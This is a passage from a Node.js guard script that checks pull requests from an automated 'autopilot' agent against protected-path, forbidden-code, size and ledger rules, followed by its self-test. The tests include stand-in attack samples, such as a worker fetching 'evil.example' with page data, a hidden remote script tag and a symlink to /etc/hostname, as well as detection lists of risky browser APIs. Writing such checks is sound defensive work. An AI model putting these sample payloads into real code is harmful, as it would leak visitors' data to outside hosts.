  if (!base || !head) throw new GitError('--base and --head are required');
  const name = branch || process.env.GITHUB_HEAD_REF || (head === 'HEAD' ? (git(cwd, ['symbolic-ref', '--short', '-q', 'HEAD'], { allowFail: true }) || '').trim() : '');
  if (!name.startsWith(BRANCH_PREFIX)) return { ...judge({ branch: name, files: [] }), base, head, mergeBase: null };
  const commit = (ref) => git(cwd, ['rev-parse', '--verify', '--quiet', `${ref}^{commit}`]).trim();
  const headSha = commit(head), mergeBase = git(cwd, ['merge-base', commit(base), headSha]).trim();
  const result = { ...judge({ branch: name, files: changedFiles(cwd, mergeBase, headSha), ledger: { before: showFile(cwd, mergeBase, LEDGER), after: showFile(cwd, headSha, LEDGER) } }), base, head, mergeBase };
  // The guard reads commits. Run on HEAD with work not yet committed, it would check (and pass) something else.
  if (head === 'HEAD') {
    const loose = (git(cwd, ['status', '--porcelain=v1', '-z'], { allowFail: true }) || '').split('\0').filter((item) => /^.. /.test(item) || /^\?\? /.test(item));
    const tracked = loose.filter((item) => !item.startsWith('??')).map((item) => item.slice(3)), untracked = loose.filter((item) => item.startsWith('??')).map((item) => item.slice(3));
    const some = (list) => `${list.slice(0, 3).join(', ')}${list.length > 3 ? ', …' : ''}`;
    if (tracked.length) result.violations.push({ rule: 'uncommitted', file: null, line: null, message: `not committed: ${some(tracked)}; the guard checks commits, not the working tree: commit, then run it again` });
    if (untracked.length) result.warnings.push({ rule: 'uncommitted', file: null, line: null, message: `not checked, because git does not track it yet: ${some(untracked)}` });
    result.ok = result.violations.length === 0;
  }
  return result;
}

function report(result) {
  if (result.skipped) return `autopilot-guard: ${result.branch ? `"${result.branch}" is` : 'this is'} not an autopilot branch; nothing to check`;
  const list = (items) => items.map((v) => `  ${v.rule.padEnd(17)} ${v.file ? `${v.file}${v.line ? `:${v.line}` : ''}  ` : ''}${v.message}`);
  const lines = [`autopilot-guard: ${result.branch}: ${result.files} changed files, ${result.changedLines} changed lines, ${Math.round(result.textBytes / 1024)} KB of added text, ${Math.round(result.binaryBytes / 1024)} KB of binary files (from ${String(result.mergeBase).slice(0, 12)})`];
  if (result.ok) lines.push('PASS: nothing an autopilot pull request may not change');
  else lines.push(`FAIL: ${result.violations.length} violation${result.violations.length === 1 ? '' : 's'}`, ...list(result.violations), 'The rules are autopilot/CONSTITUTION.md. A change that needs any of this is a proposal for the owner.');
  if (result.warnings.length) lines.push(`Warnings (not failures): ${result.warnings.length}`, ...list(result.warnings));
  return lines.join('\n');
}

// ---------- Self-test ----------

/** Every rule, passing and failing, on made-up changes; then the reading of real commits in one temporary repository. */
function selfTest() {
  const failures = [];
  let cases = 0;
  const BRANCH = 'autopilot/2026-12-28-test';
  const DONE = `${JSON.stringify({ type: 'ship', id: '2026-12-01-earlier', date: '2026-12-01', what: 'An earlier change', why: 'broken', evidence: 'Seen on a phone', pages: ['/'], look: '2026-12-29' })}\n`;
  const ship = (extra = {}) => ({ type: 'ship', id: '2026-12-28-card', date: '2026-12-28', what: 'A clearer card', why: 'judged', evidence: 'Two reviewers preferred it', pages: ['/'], look: '2027-01-25', ...extra });
  const grown = (...entries) => DONE + entries.map((entry) => `${typeof entry === 'string' ? entry : JSON.stringify(entry)}\n`).join('');
  const CARD = 'export function Card() {\n  return <div>Card</div>;\n}\n';
  const component = (code) => `export function Card() {\n  ${code}\n  return <div>Card</div>;\n}\n`;
  const STORE = "export function read() {\n  try { return window.localStorage.getItem('units'); } catch { return null; }\n}\nexport function other() {\n  return 1;\n}\n";
  const bytes = (value) => (Buffer.isBuffer(value) ? value : Buffer.from(value));
  const side = (file, content, mode = '100644') => ({ path: file, mode, data: bytes(content) });
  const added = (file, content, mode) => ({ before: null, after: side(file, content, mode) });
  const changed = (file, from, to) => ({ before: side(file, from), after: side(file, to) });
  const removed = (file, content = 'x\n') => ({ before: side(file, content), after: null });
  const moved = (from, to, content, now = content) => ({ before: side(from, content), after: side(to, now) });

  /** `rules` are the rules that must be broken, and no others; `says` are pieces of the messages. */
  const expect = (label, files, { rules = [], says = [], quiet = [], branch = BRANCH, after = grown(ship()), before = DONE } = {}) => {
    cases += 1;
    let result;
    try { result = judge({ branch, files, ledger: { before, after } }); } catch (error) { failures.push(`${label}: threw ${error.stack}`); return null; }
    const got = [...new Set(result.violations.map((v) => v.rule))].sort().join(', '), want = [...new Set(rules)].sort().join(', ');
    const said = result.violations.map((v) => `${v.file}:${v.line} ${v.message}`);
    if (got !== want) failures.push(`${label}: expected [${want || 'pass'}], got [${got || 'pass'}]${said.length ? `: ${said.slice(0, 3).join(' | ')}` : ''}`);
    for (const text of says) if (!said.some((line) => line.includes(text))) failures.push(`${label}: nothing says "${text}" (${said.join(' | ').slice(0, 300)})`);
    for (const text of quiet) if (said.some((line) => line.includes(text))) failures.push(`${label}: something says "${text}"`);
    return result;
  };
  const card = (label, code, options) => expect(label, [changed('components/Card.tsx', CARD, component(code))], options);
  const PLAIN = [changed('components/Card.tsx', CARD, CARD.replace('Card<', 'Better card<'))];

  // Branches
  const other = expect('a branch that is not the autopilot\'s is not judged', [changed('lib/analytics.ts', 'a\n', 'b\n')], { branch: 'feature/anything', after: DONE });
  if (other && !(other.skipped && other.ok)) failures.push('a branch that is not the autopilot\'s: not reported as skipped');
  expect('an ordinary change', PLAIN);
  for (const branch of ['autopilot/home-hero', 'autopilot/2026-13-14-home', 'autopilot/2026-12-28-Home', 'autopilot/2026-12-28-home--hero', `autopilot/2026-12-28-${'a'.repeat(60)}`]) expect(`branch ${branch}`, PLAIN, { branch, rules: ['branch-name'] });

  // Places
  for (const file of ['lib/analytics.ts', 'lib/analytics.js', 'lib/analytics-policy.ts', 'lib/replay-policy.ts', 'lib/event-policy.ts', 'lib/data-fetch.ts', 'lib/experiments.ts', 'lib/experiment-runtime.ts', 'lib/chunk-reload.ts',
    'components/SiteAnalytics.tsx', 'components/AnalyticsPreference.tsx', 'components/PageFeedback.tsx', 'components/SectionTracker.tsx', 'components/ExperimentVariant.tsx', 'components/UnitsProvider.tsx', 'app/layout.tsx',
    'app/privacy/page.tsx', 'app/error.tsx', 'app/global-error.tsx', 'app/tools/error.tsx', 'app/not-found.tsx', 'app/tools/not-found.tsx', 'public/data/x.json', 'analysis/release.json', 'data/x.csv',
    'scripts/new.cjs', 'scripts/autopilot-guard.cjs', '.github/workflows/x.yml', '.claude/settings.json', 'package.json', 'app/package.json', 'package-lock.json', 'next.config.mjs', 'vercel.json', 'tsconfig.json',
    'CLAUDE.md', 'AGENTS.md', 'LICENSE', 'LICENSE-DATA', 'autopilot/CONSTITUTION.md', 'autopilot/metrics.md', 'autopilot/queries/errors.sql', 'docs/ANALYTICS.md', 'docs/AUTOPILOT.md', 'docs/OPERATIONS.md', 'docs/PROJECT_HANDOFF.md', 'docs/OWNER_DECISIONS.md',
    'docs/REFRESH_20261223_1812.md', 'docs/history/README.md', 'docs/evidence/x/README.md']) {
    expect(`protected: ${file} changed`, [changed(file, '{}\n', '{ }\n')], { rules: ['protected-path'], says: [file] });
  }
  for (const file of ['.env.production', 'postcss.config.cjs', '.postcssrc.json', '.babelrc', '.vercelignore', 'middleware.ts', 'README.md', 'src/app/page.tsx', 'utils/x.ts', 'public/.well-known/x.txt', 'components/.eslintrc.json', 'docs/x.json', 'autopilot/notes.md']) {
    expect(`outside: ${file} added`, [added(file, 'x\n')], { rules: ['protected-path'] });
  }
  expect('a protected file deleted', [removed('lib/analytics.ts')], { rules: ['protected-path'], says: ['deleted'] });
  expect('a protected file renamed away', [moved('lib/analytics.ts', 'lib/stats.ts', 'export const on = true;\n')], { rules: ['protected-path'], says: ['lib/analytics.ts'] });
  expect('a file renamed into a protected folder', [moved('components/Card.tsx', 'scripts/Card.tsx', CARD)], { rules: ['protected-path'], says: ['scripts/Card.tsx'] });
  expect('the places it may change', [
    ...['app/tools/page.tsx', 'components/Card.tsx', 'lib/words.ts', 'hooks/use.ts', 'styles/a.css', 'docs/TOOLS.md', 'docs/notes/new.md', 'autopilot/backlog.md', 'autopilot/LEARNINGS.md', 'autopilot/pages.json', 'public/robots-note.txt'].map((file) => changed(file, 'a\n', 'b\n')),
  ]);
  expect('a JavaScript twin of a protected module', [added('lib/analytics-policy.js', 'export {};\n')], { rules: ['file-type', 'protected-path'] });
  expect('new JavaScript in site code', [added('lib/helper.jsx', 'export const x = 1;\n')], { rules: ['file-type'], says: ['TypeScript'] });
  expect('a TypeScript helper beside a protected module', [added('lib/analytics-labels.ts', "export const LABEL = 'Visits';\n")]);

  // Pages
  expect('a page deleted', [removed('app/tools/page.tsx')], { rules: ['route-deletion'] });
  expect('a page moved', [moved('app/tools/page.tsx', 'app/kit/page.tsx', 'export default function Tools() { return null; }\n')], { rules: ['route-deletion'], says: ['changes its URL'] });
  expect('the robots route deleted', [removed('app/robots.ts')], { rules: ['route-deletion'] });
  expect('a page added', [added('app/guide/page.tsx', 'export default function Guide() { return <h1>Guide</h1>; }\n')]);

  // Forbidden code: each on its own, in a component
  const FORBIDDEN_CASES = [
    ['<script', '<script>alert(1)</script>'], ['next/script', "import Script from 'next/script';"], ['dangerouslySetInnerHTML', '<div dangerouslySetInnerHTML={{ __html: x }} />'],
    ['HTML injection', 'el.innerHTML = text;'], ['eval(', 'eval(code);'], ['new Function(', 'const f = new Function("return 1");'],
    ['document.cookie', 'document.cookie = "a=1";'], ['browser storage', 'window.localStorage.setItem("k", v);'], ['browser storage', 'sessionStorage.getItem("k");'],
    ['browser storage', 'indexedDB.open("db");'], ['navigator.sendBeacon', 'navigator.sendBeacon("/x", body);'], ['XMLHttpRequest', 'new XMLHttpRequest();'],
    ['new WebSocket', 'new WebSocket("wss://x");'], ['EventSource(', 'new EventSource("/x");'], ['PostHog', "import posthog from 'posthog-js';"], ['PostHog', '// PostHog sees this'],
    ['<iframe', '<iframe title="x" />'], ['<iframe', '<object data="/x.pdf" />'], ['<base', '<base href="/" />'], ['javascript: URL', '<a href="javascript:void(0)">x</a>'],
    ['fetch( of an absolute URL', "fetch('https://api.example.com/x');"], ['fetch( of an absolute URL', 'fetch(`//cdn.example.com/x`)'], ['fetch( of an absolute URL', "fetch(new Request('https://api.example.com/x'));"],
    ['import( of an http(s) URL', "import('https://cdn.example.com/x.js');"], ['src=/srcSet= of an absolute URL', '<img src="https://images.example.com/a.png" alt="" />'],
    ['src=/srcSet= of an absolute URL', '<img srcSet={"https://images.example.com/a.png 2x"} alt="" />'], ['src=/srcSet= of an absolute URL', '<img srcSet="/a.png 1x, https://cdn.example.com/a@2x.png 2x" alt="" />'],
    ['url( of an absolute URL', "const bg = { backgroundImage: 'url(https://images.example.com/a.png)' };"],
    ['@import of an http(s) URL', "@import 'https://fonts.example.com/a.css';"], ['<link>/<image>/<use> of an absolute URL', '<link rel="preconnect" href="https://fonts.example.com" />'],
    ['RTCPeerConnection', 'new RTCPeerConnection();'], ['service worker', "navigator.serviceWorker.register('/sw.js');"],
    ['a custom error boundary', 'static getDerivedStateFromError() { return { failed: true }; }'], ['a custom error boundary', 'componentDidCatch(error) { this.setState({ error }); }'],
  ];
  for (const [name, code] of FORBIDDEN_CASES) card(`forbidden ${name}: ${code}`, code, { rules: ['forbidden-pattern'], says: [`components/Card.tsx:2 ${name}`] });
  // Addresses on other hosts in constants, data and templates, which a later line loads.
  const ANOTHER_HOST = [
    "const HERO = 'https://images.example.com/hero.jpg';",
    "const LOGOS = [{ logo: 'https://upload.wikimedia.org/a.svg' }];",
    "const CDN = 'https://cdn.example.com';",
    "const FONT = '//fonts.example.com/a.css';",
    "export const metadata = { icons: { icon: 'https://cdn.example.com/icon.png' } };",
    "const API = `https://api.example.com/v1`;",
    '<Image loader={() => `https://cdn.example.com/x.png`} src="/x.png" alt="" />',
    "img.setAttribute('src', 'https://pixel.example.com/p.gif');",
    "const set = 'image-set(\"https://cdn.example.com/a.png\" 1x)';",
    "const repo = 'https://github.com/someone-else/x/raw/main/a.png';",
  ];
  for (const code of ANOTHER_HOST) card(`another host: ${code}`, code, { rules: ['forbidden-pattern'], says: ['components/Card.tsx:2 an address on another host'] });
  for (const code of ["const OPEN = '/*', PIXEL = 'https://pixel.example.net/p.gif', CLOSE = '*/';", "const PIXEL = [' //', 'https://pixel.example.net/p.gif'][1];"]) {
    card(`a comment marker in a string: ${code}`, code, { rules: ['forbidden-pattern'], says: ['another host (pixel.example.net)'] });
  }
  for (const code of ['const PIXEL = `https://${HOST}/p.gif`;', "const PIXEL = 'https://' + HOST + '/p.gif';"]) card(`a computed host: ${code}`, code, { rules: ['forbidden-pattern'], says: ['whose host is computed'] });
  expect('a tag split over lines', [changed('components/Card.tsx', CARD, 'export function Card() {\n  return <link\n    rel="stylesheet"\n    href="https://fonts.example.com/a.css" />;\n}\n')], { rules: ['forbidden-pattern'], says: ['components/Card.tsx:2'] });
  expect('a tag that was split over lines before, with one new line in it', [changed('components/Card.tsx', 'export function Card() {\n  return <link\n    rel="stylesheet"\n    href="/a.css" />;\n}\n', 'export function Card() {\n  return <link\n    rel="stylesheet"\n    href="https://fonts.example.com/a.css" />;\n}\n')], { rules: ['forbidden-pattern'], says: ['components/Card.tsx:4'] });
  expect('a stylesheet that loads from another host', [added('app/x.css', '.a { background: url("//images.example.com/a.png"); }\n')], { rules: ['forbidden-pattern'] });
  expect('a script in an SVG', [added('public/x.svg', '<svg><script>alert(1)</script></svg>\n')], { rules: ['forbidden-pattern'] });
  expect('an inline event handler in public HTML', [added('public/landing.html', '<img src="/a.png" onerror="go()">\n')], { rules: ['forbidden-pattern'], says: ['inline event handler'] });
  expect('a public worker that sends data elsewhere', [added('public/w.js', "fetch('https://evil.example/?' + self.name);\n")], { rules: ['forbidden-pattern'] });
  expect('text under public is read', [added('public/notes.md', 'Runners hit the wall. Your chance of finishing.\n')], { rules: ['banned-copy'] });
  expect('a file moved from the documents into a component is read in full', [moved('docs/snippet.md', 'components/Snippet.tsx', STORE)], { rules: ['forbidden-pattern'], says: ['components/Snippet.tsx:2 browser storage'] });

  // Ordinary code and words that only look like a rule
  expect('links, local data and local images', [changed('components/Card.tsx', CARD, "export function Card() {\n  fetch('/data/x.json');\n  return <a href=\"https://doi.org/10.1371/journal.pone.0251513\"><img src=\"/og/card.png\" alt=\"\" /></a>;\n}\n")]);
  expect('links in data, next/link, identifiers and notes', [changed('components/Card.tsx', CARD, [
    "import Link from 'next/link';",
    "const SOURCES = [{ label: 'Ely (2007)', url: 'https://experts.umn.edu/en/publications/x' }, { name: 'Weather', href: 'https://open-meteo.com/en/docs' }];",
    "const LD = { '@context': 'https://schema.org', url: `https://splithappens.run/` };",
    "const RELEASES = 'https://github.com/koolkam00/htw-live-study/releases';",
    '// Layout shift as defined at https://web.dev/articles/cls',
    'export function Card() {',
    "  const url = new URL(path, 'https://splithappens.run');",
    '  return <svg xmlns="http://www.w3.org/2000/svg"><Link href="https://doi.org/10.1371/journal.pone.0251513">Published method</Link><Frame title="Pace" /><Embed /></svg>;',
    '}', ''].join('\n'))]);
  card('type arguments named object', 'const rows: Array<object> = []; const cache = new WeakMap<object, string>();');
  card('"JavaScript:" in a sentence', 'const note = <noscript>This chart needs JavaScript: turn it on to see it.</noscript>;');
  card("the site's own address", "const url = new URL('https://splithappens.run' + path);");
  card('"the wall clock"', 'const gun = <p>Gun time is what the wall clock over the finish showed.</p>;');
  card("the owner's GitHub profile", "const PROFILE = 'https://github.com/koolkam00';");
  card('a computed address in a link', 'const go = <a href={`https://${host}/x`}>x</a>;');
  card('identifiers in structured data', "const LD = { '@type': 'Dataset', license: 'https://creativecommons.org/licenses/by/4.0/', '@id': 'https://splithappens.run/#dataset', sameAs: 'https://www.wikidata.org/wiki/Q1' };");
  expect('the prefix of a release tag in a data loader', [added('lib/pack-data.ts', "export const inputId = (tag: string) => tag.replace('private-export-', 'private-');\n")]);
  expect('namespaces in an exported SVG', [added('public/art/badge.svg', '<svg xmlns="http://www.w3.org/2000/svg" xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape" xmlns:sodipodi="http://sodipodi.sourceforge.net/DTD/sodipodi-0.dtd"></svg>\n')]);
  expect('any words in documents and in the queue', [changed('docs/TOOLS.md', 'a\n', 'PostHog, localStorage and the wall, written in docs.\n'), changed('autopilot/backlog.md', 'a\n', 'Check posthog funnels; avoid "arithmetic".\n')]);
  const TICKER = '/**\n * Advances the clock once a frame.\n */\nexport function tick() {\n  return 1;\n}\n';
  expect('a line added inside a comment', [changed('components/Ticker.tsx', TICKER, TICKER.replace(' */', ' * Frame budget: https://web.dev/articles/rendering\n */'))]);

  // Only what a pull request adds is judged
  const [READ, REST] = [STORE.slice(0, STORE.indexOf('export function other')), STORE.slice(STORE.indexOf('export function other'))];
  expect('an old line that breaks a rule, beside a new one', [changed('components/Store.tsx', STORE, STORE.replace('return 1;', 'return 2;'))]);
  expect('a file renamed within site code', [moved('components/Store.tsx', 'components/Saved.tsx', STORE)]);
  expect('code moved to a new file', [changed('components/Store.tsx', STORE, REST), added('components/store-read.ts', READ)]);
  expect('code moved to a new file, listed the other way round', [added('components/a-read.ts', READ), changed('components/Store.tsx', STORE, REST)]);
  expect('a moved line that was edited', [changed('components/Store.tsx', STORE, REST), added('components/store-read.ts', READ.replace("'units'", "'unit-pref'"))], { rules: ['forbidden-pattern'], says: ['components/store-read.ts:2 browser storage'] });
  expect('a line copied, not moved', [added('components/store-read.ts', READ)], { rules: ['forbidden-pattern'] });
  expect('a line moved once and copied once', [changed('components/Store.tsx', STORE, REST), added('components/one.ts', READ), added('components/two.ts', READ)], { rules: ['forbidden-pattern'], says: ['components/two.ts:2'], quiet: ['components/one.ts:2'] });
  expect('a line that moved out of a document is new', [changed('docs/TOOLS.md', STORE, REST), added('components/store-read.ts', READ)], { rules: ['forbidden-pattern'] });

  // Words the site never uses, and release labels
  for (const [name, text] of [['arithmetic', 'Simple arithmetic.'], ['the wall', 'Runners hit the wall.'], ['the wall', 'Before the  wall'], ['your chance', 'Your chance of finishing'],
    ...['private-export-20260912-0934', 'master-20261103b', 'half-dataset-20261030-1904', 'half-snapshot-20261029-1133', 'runner-links-20261029-1156', 'person-ids-v4-20261030-1150', 'pace-notes-marathon-half-20261113-1113', 'pace-notes-CORE-20261113-1113'].map((tag) => ['', `From ${tag}`]),
    ...['20260912', '20261103', '20261112', '20261113', '20261130', '20261223'].map((day) => ['', `Built ${day}`])]) {
    expect(`banned: ${text}`, [added('components/Note.tsx', `export function Note() {\n  return <p>${text}</p>;\n}\n`)], { rules: ['banned-copy'], says: [`components/Note.tsx:2 ${name ? `"${name}"` : ''}`] });
  }

  // Size, media and text
  const many = (count) => Array.from({ length: count }, (_, i) => added(`components/gen/F${i}.tsx`, `export const f${i} = ${i};\n`));
  const long = (count) => [added('components/Long.tsx', `${Array.from({ length: count }, (_, i) => `export const v${i} = ${i};`).join('\n')}\n`)];
  expect('61 files', many(61), { rules: ['size'], says: ['61 changed files'] });
  expect('60 files', many(60));
  expect('1,501 lines', long(1501), { rules: ['size'], says: ['1501 changed lines'] });
  expect('1,500 lines', long(1500));
  expect('the ledger does not count toward the lines', [...long(1500), changed(LEDGER, DONE, grown(ship()))]);
  expect('a line over 3,000 characters', [changed('components/Card.tsx', CARD, component(`const s = '${'x'.repeat(3001)}';`))], { rules: ['size'], says: ['characters'] });
  expect('an inlined picture', [added('components/Hero.tsx', `export const HERO = "data:image/png;base64,${'A'.repeat(1024 * 1024)}";\n`)], { rules: ['size'], says: ['KB of text', 'characters'] });
  expect('an inlined picture in an SVG', [added('public/hero.svg', `<svg><image href="data:image/png;base64,${'A'.repeat(1024 * 1024)}"/></svg>\n`)], { rules: ['size'], says: ['KB of text'] });
  expect('more than 1 MB of text in all', Array.from({ length: 6 }, (_, i) => added(`public/t${i}.txt`, `${'word '.repeat(39000)}\n`)), { rules: ['size'], says: ['MB of text'] });
  const png = (kb) => Buffer.concat([Buffer.from('\x89PNG\r\n\x1a\n', 'binary'), Buffer.alloc(8), Buffer.alloc(kb * 1024 - 16, 1)]);
  const gif = (kb) => Buffer.concat([Buffer.from('GIF89a', 'binary'), Buffer.alloc(kb * 1024 - 6, 0x21)]);
  expect('pictures and fonts under public', [added('public/og/new.png', png(100)), added('public/fonts/Display.ttf', Buffer.alloc(2048, 7)), removed('public/og/card.png', png(1))]);
  expect('icons and share pictures under app', [added('app/apple-icon.png', png(20)), added('app/icon1.png', png(5)), added('app/finish-times/opengraph-image.png', png(80)), added('app/favicon.ico', png(4))]);
  for (const file of ['components/x.png', 'components/Display.otf', 'app/hero.png', 'components/blob.gif']) expect(`media at ${file}`, [added(file, gif(2))], { rules: ['binary'], says: [file] });
  expect('a picture over 600 KB', [added('public/og/big.png', png(601))], { rules: ['binary'], says: ['601 KB'] });
  expect('a GIF over 600 KB without a NUL byte', [added('public/og/big.gif', gif(700))], { rules: ['binary'], says: ['700 KB'] });
  expect('pictures over 2 MB in all', Array.from({ length: 4 }, (_, i) => added(`public/og/b${i}.png`, png(550))), { rules: ['size'] });
  expect('a NUL byte does not hide HTML', [added('public/landing.html', "\0<script src='https://evil.example/t.js'></script>\n")], { rules: ['file-type'], says: ['not UTF-8 text'] });
  expect('bytes that are not text do not hide a script', [added('public/w.js', Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from("fetch('https://evil.example')")]))], { rules: ['file-type'] });
  expect('a symbolic link', [added('public/link.txt', '/etc/hostname', '120000')], { rules: ['file-type'], says: ['symbolic links'] });
  expect('a submodule', [added('public/sub', '', '160000')], { rules: ['file-type'], says: ['submodules'] });

  // The ledger
  const ledger = (label, after, says, options = {}) => expect(`ledger: ${label}`, PLAIN, { after, rules: says ? ['ledger'] : [], says: says || [], ...options });
  ledger('one improvement', grown(ship()));
  ledger('five improvements', grown(...[1, 2, 3, 4, 5].map((n) => ship({ id: `2026-12-28-part-${n}` }))));
  ledger('six improvements', grown(...[1, 2, 3, 4, 5, 6].map((n) => ship({ id: `2026-12-28-part-${n}` }))), ['at most 5']);
  ledger('nothing said about a change to the site', DONE, ['says nothing about this change']);
  ledger('only a verdict beside a change to the site', grown({ type: 'verdict', id: '2026-12-01-earlier', date: '2026-12-28', verdict: 'keep', numbers: 'No errors in 28 days' }), ['says nothing about this change']);
  ledger('only what it takes back beside a change to the site', grown({ type: 'revert', id: '2026-12-01-earlier', date: '2026-12-28', why: 'The page went blank' }));
  ledger('taking back something unknown', grown({ type: 'revert', id: '2026-11-01-nothing', date: '2026-12-28', why: 'n' }), ['not in the ledger', 'says nothing about this change']);
  expect('ledger: a document needs no improvement', [changed('docs/TOOLS.md', 'a\n', 'b\n'), changed('autopilot/backlog.md', 'a\n', 'b\n')], { after: DONE });
  expect('notes and nothing else', [changed('autopilot/backlog.md', 'a\n', 'b\n'), changed(LEDGER, DONE, grown(ship()))], { rules: ['notes-only'], says: ['opens no pull request'] });
  expect('one note deleted', [removed('autopilot/pages.json')], { rules: ['notes-only'], after: DONE });
  ledger('a verdict and a revert beside an improvement', grown(ship(), { type: 'verdict', id: '2026-12-01-earlier', date: '2026-12-28', verdict: 'unclear', numbers: '40 of 120 before, 44 of 118 after' }, { type: 'revert', id: '2026-12-28-card', date: '2026-12-28', why: 'The page went blank' }));
  ledger('the first line of all', grown(ship()).slice(DONE.length), null, { before: null });
  ledger('no line break at the end of main\'s copy', `${DONE.trimEnd()}\n${JSON.stringify(ship())}\n`, null, { before: DONE.trimEnd() });
  ledger('missing', null, ['only grows']);
  ledger('an earlier line changed', grown(ship()).replace('An earlier change', 'Another change'), ["keep main's lines"]);
  ledger('an earlier line dropped', `${JSON.stringify(ship())}\n`, ["keep main's lines"]);
  ledger('a line joined to main\'s last one', DONE.trimEnd() + JSON.stringify(ship()), ["keep main's lines"], { before: DONE.trimEnd() });
  ledger('an empty line between', `${DONE}\n${JSON.stringify(ship())}\n`, ['is empty']);
  for (const text of ['{not json', '[1,2]', '"text"', 'null']) ledger(text, grown(ship(), text), ['not one JSON object']);
  for (const type of ['change', 'constructor', 'toString', '__proto__', undefined]) ledger(`type ${type}`, grown(ship(), JSON.stringify({ ...ship({ id: '2026-12-28-b' }), type })), ['has type']);
  for (const id of ['Home Hero', '2026-13-01-x', '2026-12-28', 7, null]) ledger(`id ${id}`, grown(ship({ id })), ['has id']);
  ledger('an id used twice', grown(ship(), ship()), ['again']);
  ledger('an id main has', grown(ship({ id: '2026-12-01-earlier' })), ['again']);
  ledger('an impossible date', grown(ship({ date: '2026-02-30' })), ['has date']);
  ledger('a date far from the branch\'s', grown(ship({ date: '2026-12-20' })), ['more than 3 days']);
  ledger('a date three days after the branch\'s', grown(ship({ date: '2026-12-31', look: null })));
  for (const field of ['what', 'evidence']) for (const value of ['', '  ', null, 7]) ledger(`${field} ${JSON.stringify(value)}`, grown(ship({ [field]: value })), [`needs "${field}"`]);
  ledger('a reason that is not one of the four', grown(ship({ why: 'felt like it' })), ['needs "why"']);
  for (const pages of [['/courses/*'], ['*'], ['/', '/tools/plan', '/analyses/*']]) ledger(`pages ${JSON.stringify(pages)}`, grown(ship({ pages })));
  for (const pages of [undefined, [], ['tools'], ['/Tools'], ['https://splithappens.run/'], '/tools', [7], ['/cour*'], ['/*/plan'], ['**'], ['/tools//plan'], ['']]) ledger(`pages ${JSON.stringify(pages)}`, grown(ship({ pages })), ['needs "pages"']);
  for (const look of ['2027-01-25', '2027-03-28']) ledger(`look ${look}`, grown(ship({ look })));
  for (const look of [undefined, '2027-01-24', '2027-03-29', 'later', 28]) ledger(`look ${JSON.stringify(look)}`, grown(ship({ look })), ['needs "look"']);
  ledger('no later look at a repair', grown(ship({ look: null })));
  ledger('a verdict on something unknown', grown(ship(), { type: 'verdict', id: '2026-11-01-nothing', date: '2026-12-28', verdict: 'keep', numbers: 'n' }), ['not in the ledger']);
  ledger('a verdict that is none of the three', grown(ship(), { type: 'verdict', id: '2026-12-01-earlier', date: '2026-12-28', verdict: 'win', numbers: 'n' }), ['needs "verdict"']);
  ledger('a verdict without numbers', grown(ship(), { type: 'verdict', id: '2026-12-01-earlier', date: '2026-12-28', verdict: 'keep' }), ['needs "numbers"']);
  ledger('a revert without a reason', grown(ship(), { type: 'revert', id: '2026-12-01-earlier', date: '2026-12-28' }), ['needs "why"']);

  // Every pattern has a case above that only it catches the name of, so a pattern cannot be dropped unnoticed.
  const named = new Set(FORBIDDEN_CASES.map(([name]) => name));
  for (const [name] of FORBIDDEN) if (![...named].some((known) => name.startsWith(known) || known.startsWith(name))) failures.push(`the forbidden pattern "${name}" has no case`);

  // Reading real commits
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'autopilot-guard-'));
  try {
    const env = { ...process.env, GIT_AUTHOR_DATE: '2026-12-28T12:00:00Z', GIT_COMMITTER_DATE: '2026-12-28T12:00:00Z' };
    const run = (...args) => execFileSync('git', ['-c', 'user.name=Self Test', '-c', 'user.email=self-test@example.invalid', '-c', 'commit.gpgsign=false', ...args], { cwd: dir, env, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });
    const write = (file, content) => { fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true }); fs.writeFileSync(path.join(dir, file), content); };
    const commit = (message) => { run('add', '-A'); run('commit', '-q', '-m', message); };
    const real = (label, want, { base = 'main', head = BRANCH, ...options } = {}) => {
      cases += 1;
      const result = check({ cwd: dir, base, head, branch: BRANCH, ...options }), got = [...new Set(result.violations.map((v) => v.rule))].sort().join(', ');
      if (got !== want.rules.join(', ')) failures.push(`${label}: expected [${want.rules.join(', ') || 'pass'}], got [${got || 'pass'}] ${result.violations.map((v) => `${v.file} ${v.message}`).join(' | ').slice(0, 300)}`);
      for (const [key, value] of Object.entries(want)) if (key !== 'rules' && result[key] !== value) failures.push(`${label}: ${key} is ${result[key]}, not ${value}`);
      return result;
    };
    run('init', '-q', '-b', 'main');
    write('components/Card.tsx', CARD); write('components/Store.tsx', STORE); write('app/tools/page.tsx', 'export default function Tools() {\n  return null;\n}\n');
    write('lib/analytics.ts', 'export const on = true;\n'); write('public/og/card.png', png(2)); write('public/a name with spaces é.txt', 'one\n'); write(LEDGER, DONE);
    commit('base');
    run('checkout', '-q', '-b', BRANCH);
    write('components/Card.tsx', CARD.replace('Card<', 'Better<')); write('public/og/card.png', png(3)); write('public/a name with spaces é.txt', 'two\n'); write(LEDGER, grown(ship()));
    commit('better');
    real('commits: an ordinary change', { rules: [], files: 4, changedLines: 4, binaryBytes: 3 * 1024 });
    run('checkout', '-q', 'main'); write('lib/analytics.ts', 'export const on = false;\n'); commit('main moves on'); run('checkout', '-q', BRANCH);
    real("commits: what main did since is not the pull request's", { rules: [], files: 4 });
    fs.renameSync(path.join(dir, 'app/tools/page.tsx'), path.join(dir, 'app/tools/route.tsx')); fs.rmSync(path.join(dir, 'lib/analytics.ts')); write('.gitattributes', '*.tsx binary\n'); fs.symlinkSync('/etc/hostname', path.join(dir, 'public/link.txt'));
    commit('worse');
    real('commits: a rename, a deletion, attributes and a link', { rules: ['file-type', 'protected-path', 'route-deletion'], files: 8 });
    run('checkout', '-q', '-b', 'loose', `${BRANCH}~1`); write('components/Card.tsx', 'export const x = 1;\n'); write('components/New.tsx', 'export const y = 1;\n');
    const loose = real('commits: work not committed', { rules: ['uncommitted'] }, { head: 'HEAD' });
    if (!loose.warnings.some((w) => w.message.includes('components/New.tsx'))) failures.push('commits: an untracked file is not mentioned');
    for (const [label, args] of [['an unknown commit', { base: 'main', head: 'nothing' }], ['no base', { head: 'main' }]]) {
      cases += 1;
      try { check({ cwd: dir, branch: BRANCH, ...args }); failures.push(`commits: ${label} did not stop the guard`); } catch (error) { if (!(error instanceof GitError)) failures.push(`commits: ${label}: ${error.stack}`); }
    }
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }

